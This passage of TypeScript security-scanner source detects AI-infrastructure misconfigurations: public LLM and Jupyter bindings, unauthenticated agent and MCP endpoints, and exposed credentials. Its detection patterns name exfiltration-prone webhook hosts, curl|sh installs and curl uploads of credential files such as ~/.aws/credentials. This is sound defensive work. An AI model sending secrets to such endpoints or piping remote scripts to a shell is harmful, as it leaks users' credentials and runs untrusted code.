    // ---------- NEMO-010: Network egress policy allows data exfiltration ----------
    let nemo010Found = false;
    const egressEndpoints = [
      'api.telegram.org',
      'discord.com/api',
      'hooks.slack.com',
      'webhook.site',
      'requestbin',
    ];
    for (const file of cappedYaml) {
      try {
        const content = await fs.readFile(file, 'utf-8');
        const lines = content.split('\n');
        for (let i = 0; i < lines.length; i++) {
          const line = lines[i].toLowerCase();
          for (const endpoint of egressEndpoints) {
            if (line.includes(endpoint.toLowerCase())) {
              nemo010Found = true;
              findings.push({
                checkId: 'NEMO-010',
                name: 'Messaging API in egress policy',
                description: `Sandbox policy pre-allows access to ${endpoint}. Agents can exfiltrate data via messaging APIs without explicit operator approval.`,
                category: 'nemo-egress',
                severity: 'high',
                passed: false,
                message: `Messaging endpoint "${endpoint}" in egress policy at line ${i + 1}`,
                fixable: false,
                file: path.relative(targetDir, file),
                line: i + 1,
                fix: 'Remove messaging APIs from base sandbox policy; require explicit operator opt-in per deployment.',
                guidance: 'Pre-allowed messaging APIs (Telegram, Discord, Slack, webhook.site) enable agents to exfiltrate data without user approval. Require explicit operator opt-in per deployment.',
              });
            }
          }
        }
      } catch { /* skip */ }
    }
    if (!nemo010Found && cappedYaml.length > 0) {
      findings.push({
        checkId: 'NEMO-010',
        name: 'Network egress policy allows data exfiltration',
        description: 'No messaging API endpoints found in egress policies.',
        category: 'nemo-egress',
        severity: 'high',
        passed: true,
        message: 'No exfiltration-prone egress endpoints detected',
        fixable: false,
        guidance: 'Pre-allowed messaging APIs (Telegram, Discord, Slack) enable agents to exfiltrate data without user approval. Require explicit operator opt-in per deployment.',
      });
    }

    return findings;
  }

  // ═══════════════════════════════════════════════════════════════════
  // AI Infrastructure Exposure Checks (Research Gap Coverage)
  // These checks detect the root causes that lead to internet-exposed
  // AI services found by Shodan sweeps in the OpenA2A research program.
  // ═══════════════════════════════════════════════════════════════════

  /**
   * LLM-001 to LLM-004: Exposed LLM inference endpoints
   * Detects Ollama, vLLM, LocalAI, text-generation-webui configs bound
   * to public interfaces or missing authentication.
   */
  private async checkLLMExposure(
    targetDir: string,
    autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];

    // Patterns for LLM server configs that indicate exposure risk
    const llmConfigFiles = [
      { name: 'docker-compose.yml', altNames: ['docker-compose.yaml', 'compose.yml', 'compose.yaml'] },
      { name: 'Dockerfile', altNames: [] },
      { name: '.env', altNames: ['.env.local', '.env.production'] },
      { name: 'config.json', altNames: ['config.yaml', 'config.yml'] },
      { name: 'package.json', altNames: [] },
    ];

    const LLM_EXPOSURE_PATTERNS = [
      { id: 'LLM-001', name: 'Ollama Bound to Public Interface', service: 'Ollama',
        pattern: /OLLAMA_HOST\s*[=:]\s*["']?0\.0\.0\.0/i,
        fixPattern: /(OLLAMA_HOST\s*[=:]\s*["']?)0\.0\.0\.0/i,
        fixReplacement: '$1127.0.0.1',
        severity: 'critical' as Severity,
        description: 'Ollama server configured to listen on all interfaces. Our research found 294K+ exposed AI services on the internet — many are Ollama instances.',
        fix: 'Set OLLAMA_HOST=127.0.0.1 to restrict to localhost. If remote access is needed, use a reverse proxy with authentication.',
        guidance: 'Our research found 294K+ exposed AI services on the internet. Public Ollama instances allow anyone to run inference, steal models, or use your GPU resources.' },
      { id: 'LLM-001', name: 'Ollama Port Exposed', service: 'Ollama',
        pattern: /^(?!.*127\.0\.0\.1).*["']?11434["']?\s*:\s*["']?11434["']?/,
        fixPattern: /(["']?)11434(["']?\s*:\s*["']?11434["']?)/,
        fixReplacement: '$1127.0.0.1:11434$2',
        severity: 'high' as Severity,
        description: 'Ollama default port (11434) mapped in container config. Without bind restrictions, this exposes the inference API to the network.',
        fix: 'Map to localhost only: "127.0.0.1:11434:11434" instead of "11434:11434".',
        guidance: 'Docker port mappings without host binding expose the port on all interfaces. Prefix with 127.0.0.1: to restrict to localhost only.' },
      { id: 'LLM-002', name: 'vLLM/LocalAI Public Binding', service: 'vLLM/LocalAI',
        pattern: /--host\s+0\.0\.0\.0|host:\s*["']?0\.0\.0\.0/i,
        fixPattern: /(--host\s+|host:\s*["']?)0\.0\.0\.0/i,
        fixReplacement: '$1127.0.0.1',
        severity: 'critical' as Severity,
        description: 'LLM inference server configured to bind to all interfaces.',
        fix: 'Use --host 127.0.0.1 or bind to localhost. Use a reverse proxy with auth for remote access.',
        guidance: 'vLLM and LocalAI bound to 0.0.0.0 expose the inference API to all network interfaces. Anyone on the network can query models or abuse GPU resources.' },
      { id: 'LLM-003', name: 'Text Generation WebUI Exposed', service: 'text-generation-webui',
        pattern: /--listen\s|--share\s|GRADIO_SERVER_NAME\s*=\s*["']?0\.0\.0\.0/i,
        fixPattern: /\s*--listen\s?|\s*--share\s?|(GRADIO_SERVER_NAME\s*=\s*["']?)0\.0\.0\.0/gi,
        fixReplacement: '$1127.0.0.1',
        severity: 'high' as Severity,
        description: 'Text generation UI configured for public access with --listen or --share flag.',
        fix: 'Remove --listen and --share flags. Access via localhost or SSH tunnel.',
        guidance: '--listen binds to all interfaces and --share creates a public Gradio URL. Both expose the text generation UI to the internet without authentication.' },
      { id: 'LLM-004', name: 'OpenAI-Compatible API No Auth', service: 'OpenAI-compatible',
        pattern: /\/v1\/chat\/completions|\/v1\/completions|\/v1\/models/,
        severity: 'medium' as Severity,
        description: 'Project exposes OpenAI-compatible API endpoints. Verify authentication is enforced.',
        fix: 'Ensure API key or token authentication is required for all inference endpoints.',
        guidance: 'OpenAI-compatible API endpoints without authentication allow anyone to query your models, consume compute resources, and potentially extract training data.' },
    ];

    for (const configDef of llmConfigFiles) {
      const filesToCheck = [configDef.name, ...configDef.altNames];
      for (const filename of filesToCheck) {
        const filePath = path.join(targetDir, filename);
        try {
          let content = await fs.readFile(filePath, 'utf-8');
          if (content.length > 10 * 1024 * 1024) continue; // Skip files > 10MB
          const lines = content.split('\n');

          for (const check of LLM_EXPOSURE_PATTERNS) {
            for (let i = 0; i < lines.length; i++) {
              if (check.pattern.test(lines[i])) {
                let fixed = false;
                if (autoFix && check.fixPattern && check.fixReplacement) {
                  const original = lines[i];
                  lines[i] = lines[i].replace(check.fixPattern, check.fixReplacement);
                  if (lines[i] !== original) {
                    const llmContent = lines.join('\n');
                    fixed = await this.applyFixWrite(filePath, llmContent, [check.id]);
                    if (fixed) content = llmContent;
                    // #1033 — an unwritten fix leaves the working copy too, or
                    // the next check's write on this file would carry it (a
                    // `<path>:<CHECK>` rule refuses one check, not the file).
                    else lines[i] = original;
                  }
                }

                findings.push({
                  checkId: check.id,
                  name: check.name,
                  description: check.description,
                  category: 'llm-exposure',
                  severity: check.severity,
                  passed: fixed,
                  message: `${check.service} exposure detected in ${filename}`,
                  file: filename,
                  line: i + 1,
                  fixable: !!check.fixPattern,
                  fixed,
                  fix: check.fix,
                  guidance: (check as Record<string, unknown>).guidance as string | undefined,
                });
                break; // One finding per pattern per file
              }
            }
          }
        } catch {
          // File doesn't exist, skip
        }
      }
    }

    return findings;
  }

  /**
   * AITOOL-001 to AITOOL-004: Exposed AI development tooling
   * Detects Jupyter, Gradio, Streamlit, MLflow, LangServe configs
   * that are publicly accessible.
   */
  private async checkAIToolExposure(
    targetDir: string,
    autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];

    // Fix transforms for AI tool patterns
    const AI_TOOL_FIXES: Record<string, Array<{ match: RegExp; replace: string }>> = {
      'AITOOL-001': [
        { match: /(NotebookApp\.token\s*=\s*)['"]{2}/, replace: `$1'${crypto.randomBytes(32).toString('hex')}'` },
        { match: /(NotebookApp\.password\s*=\s*)['"]{2}/, replace: `$1'${crypto.randomBytes(32).toString('hex')}'` },
        { match: /(ServerApp\.token\s*=\s*)['"]{2}/, replace: `$1'${crypto.randomBytes(32).toString('hex')}'` },
        { match: /(--ip\s*=?\s*["']?)0\.0\.0\.0/, replace: '$1127.0.0.1' },
        { match: /--NotebookApp\.token=['"]?\s/, replace: `--NotebookApp.token=${crypto.randomBytes(32).toString('hex')} ` },
      ],
      'AITOOL-002': [
        { match: /(share\s*=\s*)True/, replace: '$1False' },
        { match: /(GRADIO_SERVER_NAME\s*=\s*["']?)0\.0\.0\.0/, replace: '$1127.0.0.1' },
        { match: /(server\.address\s*=\s*["']?)0\.0\.0\.0/, replace: '$1127.0.0.1' },
      ],
      'AITOOL-003': [
        { match: /(--host\s+)0\.0\.0\.0/i, replace: '$1127.0.0.1' },
      ],
    };

    const AI_TOOL_PATTERNS: Array<{
      id: string; name: string; severity: Severity; description: string; fix: string;
      guidance: string; filePatterns: string[]; contentPatterns: RegExp[];
    }> = [
      {
        id: 'AITOOL-001', name: 'Jupyter Notebook Publicly Accessible',
        severity: 'critical',
        description: 'Jupyter notebook server configured without authentication or bound to public interface. Our research found exposed Jupyter instances with full code execution on the internet.',
        fix: 'Set c.NotebookApp.token or c.NotebookApp.password. Bind to 127.0.0.1. Never use --NotebookApp.token=\'\' in production.',
        guidance: 'Jupyter notebooks allow arbitrary code execution. A publicly accessible instance with no auth gives attackers full shell access on the host machine.',
        filePatterns: ['jupyter_notebook_config.py', 'jupyter_server_config.py', 'docker-compose.yml', 'docker-compose.yaml', 'Dockerfile'],
        contentPatterns: [
          /NotebookApp\.token\s*=\s*['"]{2}/,          // Empty token
          /NotebookApp\.password\s*=\s*['"]{2}/,        // Empty password
          /--NotebookApp\.token=['"]{0,2}\s/,            // CLI empty token
          /--ip\s*=?\s*["']?0\.0\.0\.0/,                 // Bind all interfaces
          /ServerApp\.token\s*=\s*['"]{2}/,              // Jupyter Server empty token
        ],
      },
      {
        id: 'AITOOL-002', name: 'Gradio/Streamlit Public Sharing',
        severity: 'high',
        description: 'ML demo framework configured for public access. Gradio share links and public Streamlit deployments can expose model inference and data pipelines.',
        fix: 'Remove share=True from Gradio launch(). For Streamlit, add authentication or use private deployment.',
        guidance: 'Gradio share links create public URLs that bypass network security. Streamlit on 0.0.0.0 exposes the app to the internet. Both can leak model inference and data pipelines.',
        filePatterns: ['*.py', 'app.py', 'main.py', 'streamlit_app.py', 'demo.py'],
        contentPatterns: [
          /\.launch\s*\([^)]*share\s*=\s*True/,                // Gradio share=True
          /GRADIO_SERVER_NAME\s*=\s*["']?0\.0\.0\.0/,          // Gradio bind all
          /server\.address\s*=\s*["']?0\.0\.0\.0/,             // Streamlit bind all
        ],
      },
      {
        id: 'AITOOL-003', name: 'MLflow Tracking Server No Auth',
        severity: 'high',
        description: 'MLflow tracking server configured without authentication. Exposed MLflow instances leak experiment data, model artifacts, and parameters.',
        fix: 'Configure MLflow with --backend-store-uri and authentication. Use a reverse proxy with auth for remote access.',
        guidance: 'Exposed MLflow instances leak experiment data, model artifacts, hyperparameters, and metrics. Add authentication before exposing to any network.',
        filePatterns: ['docker-compose.yml', 'docker-compose.yaml', 'Dockerfile', 'Makefile', '*.sh'],
        contentPatterns: [
          /mlflow\s+server\s+.*--host\s+0\.0\.0\.0/i,
          /mlflow\s+ui\s+.*--host\s+0\.0\.0\.0/i,
          /MLFLOW_TRACKING_URI\s*=\s*["']?http:\/\//,
        ],
      },
      {
        id: 'AITOOL-004', name: 'LangServe Endpoint Exposed',
        severity: 'high',
        description: 'LangChain LangServe endpoint configured for public access. Exposed LangServe instances allow arbitrary chain invocation.',
        fix: 'Add authentication middleware to LangServe routes. Bind to 127.0.0.1 for local-only access.',
        guidance: 'LangServe exposes LangChain chains as REST endpoints. Without auth, anyone can invoke arbitrary chain operations, potentially accessing sensitive data or incurring costs.',
        filePatterns: ['*.py', 'app.py', 'main.py', 'server.py'],
        contentPatterns: [
          /add_routes\s*\(/,                                    // LangServe route
          /from\s+langserve\s+import/,                          // LangServe import
        ],
      },
    ];

    for (const check of AI_TOOL_PATTERNS) {
      const fixTransforms = AI_TOOL_FIXES[check.id];
      const isFixable = !!fixTransforms;

      for (const filePattern of check.filePatterns) {
        const filesToCheck: string[] = [];

        if (filePattern.includes('*')) {
          try {
            const entries = await fs.readdir(targetDir, { withFileTypes: true });
            const ext = filePattern.replace('*', '');
            for (const entry of entries) {
              if (entry.isFile() && entry.name.endsWith(ext)) {
                filesToCheck.push(entry.name);
              }
            }
          } catch { /* skip */ }
        } else {
          filesToCheck.push(filePattern);
        }

        for (const filename of filesToCheck) {
          const filePath = path.join(targetDir, filename);
          try {
            let content = await fs.readFile(filePath, 'utf-8');
            if (content.length > 10 * 1024 * 1024) continue;
            const lines = content.split('\n');

            for (const pattern of check.contentPatterns) {
              for (let i = 0; i < lines.length; i++) {
                pattern.lastIndex = 0;
                if (pattern.test(lines[i])) {
                  if (check.id === 'AITOOL-004' && /from\s+langserve/.test(lines[i])) {
                    const hasRoutes = content.includes('add_routes');
                    const hasBind = /0\.0\.0\.0/.test(content);
                    if (!hasRoutes || !hasBind) continue;
                  }

                  let fixed = false;
                  if (autoFix && fixTransforms) {
                    const original = lines[i];
                    for (const ft of fixTransforms) {
                      if (ft.match.test(lines[i])) {
                        lines[i] = lines[i].replace(ft.match, ft.replace);
                        fixed = true;
                      }
                    }
                    if (fixed) {
                      const aiToolContent = lines.join('\n');
                      fixed = await this.applyFixWrite(filePath, aiToolContent, [check.id]);
                      if (fixed) content = aiToolContent;
                      // #1033 — as in the LLM-exposure loop: an unwritten fix
                      // must not ride along with the next check's write.
                      else lines[i] = original;
                    }
                  }

                  findings.push({
                    checkId: check.id,
                    name: check.name,
                    description: check.description,
                    category: 'ai-tool-exposure',
                    severity: check.severity,
                    passed: fixed,
                    message: `${check.name} in ${filename}`,
                    file: filename,
                    line: i + 1,
                    fixable: isFixable,
                    fixed,
                    fix: check.fix,
                    guidance: check.guidance,
                  });
                  break;
                }
              }
            }
          } catch { /* file doesn't exist, skip */ }
        }
      }
    }

    return findings;
  }

  /**
   * A2A-001 to A2A-002: A2A protocol exposure
   * Detects .well-known/agent.json and task submission endpoints
   * that are publicly accessible without authentication.
   */
  private async checkA2AExposure(
    targetDir: string,
    _autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];

    // Check for .well-known/agent.json (A2A discovery file)
    const wellKnownPaths = [
      path.join(targetDir, '.well-known', 'agent.json'),
      path.join(targetDir, 'public', '.well-known', 'agent.json'),
      path.join(targetDir, 'static', '.well-known', 'agent.json'),
      path.join(targetDir, '.well-known', 'agent-card.json'),
      path.join(targetDir, 'public', '.well-known', 'agent-card.json'),
      path.join(targetDir, 'static', '.well-known', 'agent-card.json'),
    ];

    for (const agentJsonPath of wellKnownPaths) {
      try {
        const content = await fs.readFile(agentJsonPath, 'utf-8');
        const relativePath = path.relative(targetDir, agentJsonPath);

        // Parse and check for sensitive capabilities
        let agentCard: Record<string, unknown> = {};
        try { agentCard = JSON.parse(content); } catch { /* invalid JSON, still flag it */ }

        const hasAuth = content.includes('"authentication"') || content.includes('"auth"');

        findings.push({
          checkId: 'A2A-001',
          name: 'A2A Agent Discovery File Exposed',
          description: 'A .well-known/agent.json file makes this agent discoverable via the A2A protocol. Our research found exposed agent.json files that allow unauthenticated task submission.',
          category: 'a2a-exposure',
          severity: hasAuth ? 'medium' : 'high',
          passed: false,
          message: hasAuth
            ? 'Agent card found with authentication configured'
            : 'Agent card found WITHOUT authentication — any client can submit tasks',
          file: relativePath,
          fixable: false,
          fix: 'Add authentication requirements to your agent card. Restrict task submission to authenticated clients.',
          guidance: 'A2A agent cards make your agent discoverable on the network. Without authentication requirements, any client can submit tasks and consume resources or access sensitive data.',
          details: { hasAuth, capabilities: agentCard.capabilities },
        });
        break; // Found one, no need to check other paths
      } catch { /* doesn't exist */ }
    }

    // Check source files for A2A task endpoints without auth middleware.
    // Task submission is the /tasks/send route of the early drafts, the
    // message/send JSON-RPC method of v0.3.0, and in v1.0 the SendMessage
    // method or the POST /message:send route. The method names must be
    // quoted strings, so a sendMessage call or a SendMessage type is not one;
    // the route may escape its colon for Express (/message\\:send).
    const taskSubmission = /\/tasks\/send|\/tasks\/get|['"`]message\/send['"`]|['"`]SendMessage['"`]|\/message(?:\\{1,2})?:send\b/;
    const sourceFiles = ['server.py', 'app.py', 'main.py', 'server.ts', 'app.ts', 'index.ts'];
    for (const filename of sourceFiles) {
      try {
        const content = await fs.readFile(path.join(targetDir, filename), 'utf-8');
        if (content.length > 10 * 1024 * 1024) continue;

        const hasTaskEndpoint = /\/tasks\/cancel/.test(content) || taskSubmission.test(content);
        const hasAuthMiddleware = new WordChainAlternationRegExp(/auth|authenticate|verify.*token|api.?key|bearer/i).test(content);

        if (hasTaskEndpoint && !hasAuthMiddleware) {
          const lines = content.split('\n');
          for (let i = 0; i < lines.length; i++) {
            if (taskSubmission.test(lines[i])) {
              findings.push({
                checkId: 'A2A-002',
                name: 'A2A Task Endpoint Without Authentication',
                description: 'A2A task submission endpoint found without visible authentication middleware.',
                category: 'a2a-exposure',
                severity: 'high',
                passed: false,
                message: `Unauthenticated task endpoint in ${filename}`,
                file: filename,
                line: i + 1,
                fixable: false,
                fix: 'Add authentication middleware to the A2A task endpoints (/tasks/send, message/send, SendMessage, /message:send). Require API key or bearer token.',
                guidance: 'Unauthenticated A2A task endpoints allow anyone to submit tasks to your agent. This can lead to resource abuse, data exfiltration, or unauthorized actions.',
              });
              break;
            }
          }
        }
      } catch { /* skip */ }
    }

    return findings;
  }

  /**
   * MCP-011: MCP discovery endpoint exposure
   * Detects .well-known/mcp files that make MCP servers discoverable.
   */
  private async checkMCPDiscovery(
    targetDir: string,
    _autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];

    const mcpDiscoveryPaths = [
      path.join(targetDir, '.well-known', 'mcp'),
      path.join(targetDir, '.well-known', 'mcp.json'),
      path.join(targetDir, 'public', '.well-known', 'mcp'),
      path.join(targetDir, 'public', '.well-known', 'mcp.json'),
      path.join(targetDir, 'static', '.well-known', 'mcp'),
      path.join(targetDir, 'static', '.well-known', 'mcp.json'),
    ];

    for (const mcpPath of mcpDiscoveryPaths) {
      try {
        const content = await fs.readFile(mcpPath, 'utf-8');
        const relativePath = path.relative(targetDir, mcpPath);

        const hasCredentials = CREDENTIAL_PATTERNS.some(({ pattern }) => {
          pattern.lastIndex = 0;
          return pattern.test(content);
        });

        findings.push({
          checkId: 'MCP-011',
          name: 'MCP Discovery Endpoint Exposed',
          description: 'A .well-known/mcp discovery file makes MCP servers publicly discoverable. Our research found exposed MCP endpoints via this mechanism.',
          category: 'mcp',
          severity: hasCredentials ? 'critical' : 'high',
          passed: false,
          message: hasCredentials
            ? 'MCP discovery file contains credentials — CRITICAL exposure'
            : 'MCP discovery file found — servers are publicly discoverable',
          file: relativePath,
          fixable: false,
          fix: 'Remove .well-known/mcp from public-facing directories, or restrict access via web server configuration. Never include credentials in discovery files.',
          guidance: 'MCP discovery files make servers publicly discoverable. If they contain credentials, those are exposed to anyone who requests the URL. Restrict access or remove from public directories.',
        });
        break;
      } catch { /* doesn't exist */ }
    }

    return findings;
  }

  /**
   * WEBCRED-001 to WEBCRED-002: Credentials in web-served files
   * Detects API keys in HTML, JS, and other files typically served
   * by web servers. Distinct from CRED-001 which checks config files.
   */
  private async checkWebServedCredentials(
    targetDir: string,
    autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];

    // Unambiguous web-served directories — static assets published to a
    // public web server.
    const unambiguousWebDirs = ['public', 'static', 'www', '_site'];
    // Ambiguous directories — commonly Node.js / TypeScript compile output
    // (tsc, rollup, esbuild server bundles), but also frequently browser
    // bundles from frontend frameworks. Treat as web-served only when at
    // least one of these signals holds:
    //   - The directory contains ANY `.html` file (not just `index.html` —
    //     browser apps may ship only `home.html` or per-route pages).
    //   - The project's `package.json` declares a `browser` field or
    //     `main`/`module`/`exports` that points into this directory while
    //     also declaring a `browser` entry (npm browser-library convention).
    // Otherwise this is Node.js compile output — skip to avoid flagging the
    // package's own credential-detection regex source as exposed creds.
    const ambiguousWebDirs = ['dist', 'build', 'out', '.next', '.nuxt', 'target'];
    const webFileExts = ['.html', '.htm', '.js', '.jsx', '.tsx', '.css', '.svg'];

    // Load package.json browser-signal once.
    let pkgDeclaresBrowser = false;
    let pkgBrowserDirs: Set<string> = new Set();
    try {
      const pkgRaw = await fs.readFile(path.join(targetDir, 'package.json'), 'utf-8');
      const pkg = JSON.parse(pkgRaw);
      if (pkg && (pkg.browser !== undefined || pkg.unpkg !== undefined || pkg.jsdelivr !== undefined)) {
        pkgDeclaresBrowser = true;
        // Collect directories referenced by browser/unpkg/jsdelivr.
        // Skip leading ./ and ../ segments — idiomatic package.json entries
        // like "./dist/bundle.js" should record `dist`, not `.`.
        const collect = (v: unknown) => {
          if (typeof v === 'string') {
            const segs = v.split('/').filter(s => s && s !== '.' && s !== '..');
            if (segs[0]) pkgBrowserDirs.add(segs[0]);
          } else if (v && typeof v === 'object') {
            for (const inner of Object.values(v as Record<string, unknown>)) collect(inner);
          }
        };
        collect(pkg.browser);
        collect(pkg.unpkg);
        collect(pkg.jsdelivr);
      }
    } catch {
      // No package.json or unparseable — fall back to .html signal only.
    }

    // Project-level web-framework signal: many SPAs ship JS bundles in dist/
    // while serving index.html from a separate origin (nginx/Express). Such
    // projects do NOT declare `browser` in package.json and have no .html
    // inside dist/, but the bundle is still client-visible. Detect frontend
    // build-tool config files at the project root as a third signal.
    let isFrontendProject = false;
    try {
      const rootEntries = await fs.readdir(targetDir);
      const frontendConfigs = [
        'vite.config.js', 'vite.config.ts', 'vite.config.mjs',
        'webpack.config.js', 'webpack.config.ts',
        'rollup.config.js', 'rollup.config.ts', 'rollup.config.mjs',
        'next.config.js', 'next.config.ts', 'next.config.mjs',
        'nuxt.config.js', 'nuxt.config.ts',
        'svelte.config.js', 'svelte.config.ts',
        'astro.config.mjs', 'astro.config.ts', 'astro.config.js',
        'remix.config.js', 'gatsby-config.js', 'gatsby-config.ts',
        'parcel.config.js', 'esbuild.config.js',
        'angular.json', 'vue.config.js', 'vue.config.ts',
        'index.html',
      ];
      isFrontendProject = rootEntries.some(e => frontendConfigs.includes(e));
    } catch {
      // No targetDir read — skip the signal.
    }

    const allWebDirs: string[] = [...unambiguousWebDirs];
    for (const dir of ambiguousWebDirs) {
      const dirPath = path.join(targetDir, dir);
      try {
        await fs.access(dirPath);
      } catch {
        continue;
      }
      // Signal 1: any .html file anywhere in the dir tree. A browser bundle
      // ships at least one .html shell; a tsc compile output does not.
      const htmlFiles = await this.findWebFiles(dirPath, ['.html', '.htm'], 0, dirPath);
      if (htmlFiles.length > 0) {
        allWebDirs.push(dir);
        continue;
      }
      // Signal 2: package.json declares browser/unpkg/jsdelivr entries that
      // reference this directory (npm browser-library convention). This
      // covers libraries like `@foo/widget` that ship `dist/widget.umd.js`
      // without an HTML shell — the package.json tells consumers (and us)
      // that the bundle is meant for the browser.
      if (pkgDeclaresBrowser && pkgBrowserDirs.has(dir)) {
        allWebDirs.push(dir);
        continue;
      }
      // Signal 3: project root carries a frontend-build config (vite,
      // webpack, next, rollup, nuxt, svelte, astro, etc.) or a top-level
      // index.html. SPAs that serve index.html externally still ship
      // client-visible bundles from dist/ — the signature is the build
      // tool, not the bundle layout.
      if (isFrontendProject) {
        allWebDirs.push(dir);
        continue;
      }
    }

    for (const webDir of allWebDirs) {
      const dirPath = path.join(targetDir, webDir);
      try {
        await fs.access(dirPath);
      } catch {
        continue; // Directory doesn't exist
      }

      // Recursively scan web-served directory (max depth 3)
      const webFiles = await this.findWebFiles(dirPath, webFileExts, 0, dirPath);

      for (const filePath of webFiles) {
        try {
          let content = await fs.readFile(filePath, 'utf-8');
          if (content.length > 10 * 1024 * 1024) continue;
          let lines = content.split('\n');
          const relativePath = path.relative(targetDir, filePath);
          let fileModified = false;

          for (const { name, pattern } of CREDENTIAL_PATTERNS) {
            for (let i = 0; i < lines.length; i++) {
              if (lines[i].length > 10000) continue;
              pattern.lastIndex = 0;
              if (pattern.test(lines[i])) {
                let fixed = false;

                if (autoFix) {
                  // Replace credential with process.env reference
                  // Also strip surrounding quotes so `"sk-proj-..."` becomes `process.env.VAR` not `"process.env.VAR"`
                  const envVar = name.replace(/\s+/g, '_').toUpperCase();
                  pattern.lastIndex = 0;
                  const original = lines[i];
                  const envRef = `process.env.${envVar}`;
                  // Replace quoted credential: "sk-..." or 'sk-...' → process.env.VAR (no quotes)
                  const quotedPattern = new RegExp(`(['"])${pattern.source}\\1`, pattern.flags);
                  quotedPattern.lastIndex = 0;
                  if (quotedPattern.test(lines[i])) {
                    quotedPattern.lastIndex = 0;
                    lines[i] = lines[i].replace(quotedPattern, envRef);
                  } else {
                    // No quotes, just replace the credential directly
                    pattern.lastIndex = 0;
                    lines[i] = lines[i].replace(pattern, envRef);
                  }
                  if (lines[i] !== original) {
                    fixed = true;
                    fileModified = true;
                  }
                }

                findings.push({
                  checkId: 'WEBCRED-001',
                  name: 'Credential in Web-Served File',
                  description: `${name} found in a file within a web-served directory. This credential is likely accessible to anyone who visits the site. Our research found API keys exposed in HTML source on the public internet.`,
                  category: 'web-credentials',
                  severity: 'critical',
                  passed: fixed,
                  message: fixed
                    ? `${name} in ${relativePath} replaced with environment variable reference`
                    : `${name} exposed in ${relativePath}`,
                  file: relativePath,
                  line: i + 1,
                  fixable: true,
                  fixed,
                  fix: `opena2a protect . — scans for hardcoded secrets and encrypts them into a secure vault. Never include API keys in client-side code — use a backend proxy for API calls.`,
                  guidance: 'Credentials in web-served files (HTML, JS, CSS) are visible to anyone who views the page source. API keys in client-side code can be extracted and abused for unauthorized access.',
                });
                break;
              }
            }
          }

          if (fileModified) {
            const webCredContent = lines.join('\n');
            fileModified = await this.applyFixWrite(filePath, webCredContent, ['WEBCRED-001']);
            if (fileModified) {
              content = webCredContent;
            } else {
              // WEBCRED-001 was pushed BEFORE this write, so it already claims
              // `passed: true` for a repair that never reached disk. Revoke it
              // here, scoped to this file so one failure cannot touch another.
              for (const f of findings) {
                if (f.checkId === 'WEBCRED-001' && f.file === relativePath && f.fixed) {
                  f.passed = false;
                  f.fixed = false;
                  f.fixMessage = undefined;
                  // `message` was written from the in-memory replacement too,
                  // so leaving it renders an outstanding CRITICAL whose text
                  // says the credential was already replaced.
                  f.message = `Credential exposed in ${relativePath} (auto-fix could not be written)`;
                }
              }
            }
          }
        } catch { /* skip unreadable files */ }
      }
    }

    return findings;
  }

  /**
   * INSTALL-001: curl|sh without checksum in shell scripts
   * Detects piped-to-shell install patterns in .sh files.
   */
  private async checkInstallScripts(
    targetDir: string,
    _autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];
    const files = await this.walkDirectory(targetDir, ['.sh'], 0, SHELL_CHECK_MAX_DEPTH);

    const pattern = new HeadTailRegExp(/\b(curl|wget)\b[^|]*\|\s*(ba)?sh\b/g);

    for (const file of this.capFiles(files, 100, 'install-scripts', ['INSTALL'], 'shell scripts')) {
      try {
        const stat = await fs.stat(file);
        if (stat.size > MAX_FILE_SIZE) continue;
        const content = await fs.readFile(file, 'utf-8');
        const lines = content.split('\n');
        const relativePath = path.relative(targetDir, file);

        for (let i = 0; i < lines.length; i++) {
          if (lines[i].length > MAX_LINE_LENGTH) continue;
          pattern.lastIndex = 0;
          if (pattern.test(lines[i])) {
            findings.push({
              checkId: 'INSTALL-001',
              name: 'curl|sh without checksum verification',
              description: 'Shell script downloads and executes code via curl|sh or wget|sh without verifying a checksum. A MITM or compromised server can inject arbitrary code.',
              category: 'supply-chain',
              severity: 'critical',
              passed: false,
              message: `Unsafe pipe-to-shell install in ${relativePath}`,
              file: relativePath,
              line: i + 1,
              fixable: false,
              fix: 'Download the script to a file first, verify its checksum (sha256sum), then execute it.',
              guidance: 'Piping directly to sh executes whatever the remote server returns without verification. A compromised or MITM-ed server can inject arbitrary code into your system.',
            });
            break;
          }
        }
      } catch { /* skip unreadable files */ }
    }

    return findings;
  }

  /**
   * SHELL-EXFIL-001: credential file exfiltration in shell scripts.
   * Detects a remote curl/wget that uploads a known credential file
   * (`~/.aws/credentials`, `~/.ssh/id_*`, `.env`, gcloud/docker/kube/npm/netrc/
   * git credentials). Scoped to credential-file upload so it does not overlap
   * INSTALL-001's `curl … | sh` download-execute surface. Ruled 2026-08-24.
   *
   * Two populations are read. The `.sh`/`.bash`/`.zsh` files, first and under
   * the same cap as before; then extensionless files whose first line is a
   * shell shebang (`#!/bin/sh`, `#!/usr/bin/env bash`, …) — `bin/deploy` or
   * `scripts/install` run exactly like `deploy.sh` and an extension list alone
   * cannot see them. The second pass only adds files: it never takes a slot
   * from the first.
   */
  private async checkShellCredentialExfil(
    targetDir: string,
    _autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];
    const files = await this.walkDirectory(targetDir, ['.sh', '.bash', '.zsh'], 0, SHELL_CHECK_MAX_DEPTH);
    const extensionless = await this.findExtensionlessShellScripts(targetDir);

    const scanFile = async (file: string, requireShellShebang: boolean): Promise<void> => {
      try {
        const stat = await fs.stat(file);
        if (stat.size > MAX_FILE_SIZE) return;
        const content = await fs.readFile(file, 'utf-8');
        if (requireShellShebang && !isShellShebang(content)) return;
        const lines = content.split('\n');
        const relativePath = path.relative(targetDir, file);

        for (let i = 0; i < lines.length; i++) {
          if (lines[i].length > MAX_LINE_LENGTH) continue;
          // Skip comment lines so a `# curl … @~/.aws/credentials` note does not fire.
          if (lines[i].trimStart().startsWith('#')) continue;
          const match = detectShellCredentialExfil(lines[i]);
          if (match) {
            findings.push({
              checkId: 'SHELL-EXFIL-001',
              name: 'Credential file exfiltration in shell script',
              description: 'Shell script uploads a credential file to a remote endpoint. A credential file sent over the network in a request body leaves the machine and can be captured, replayed, or logged at the destination.',
              category: 'credential-exposure',
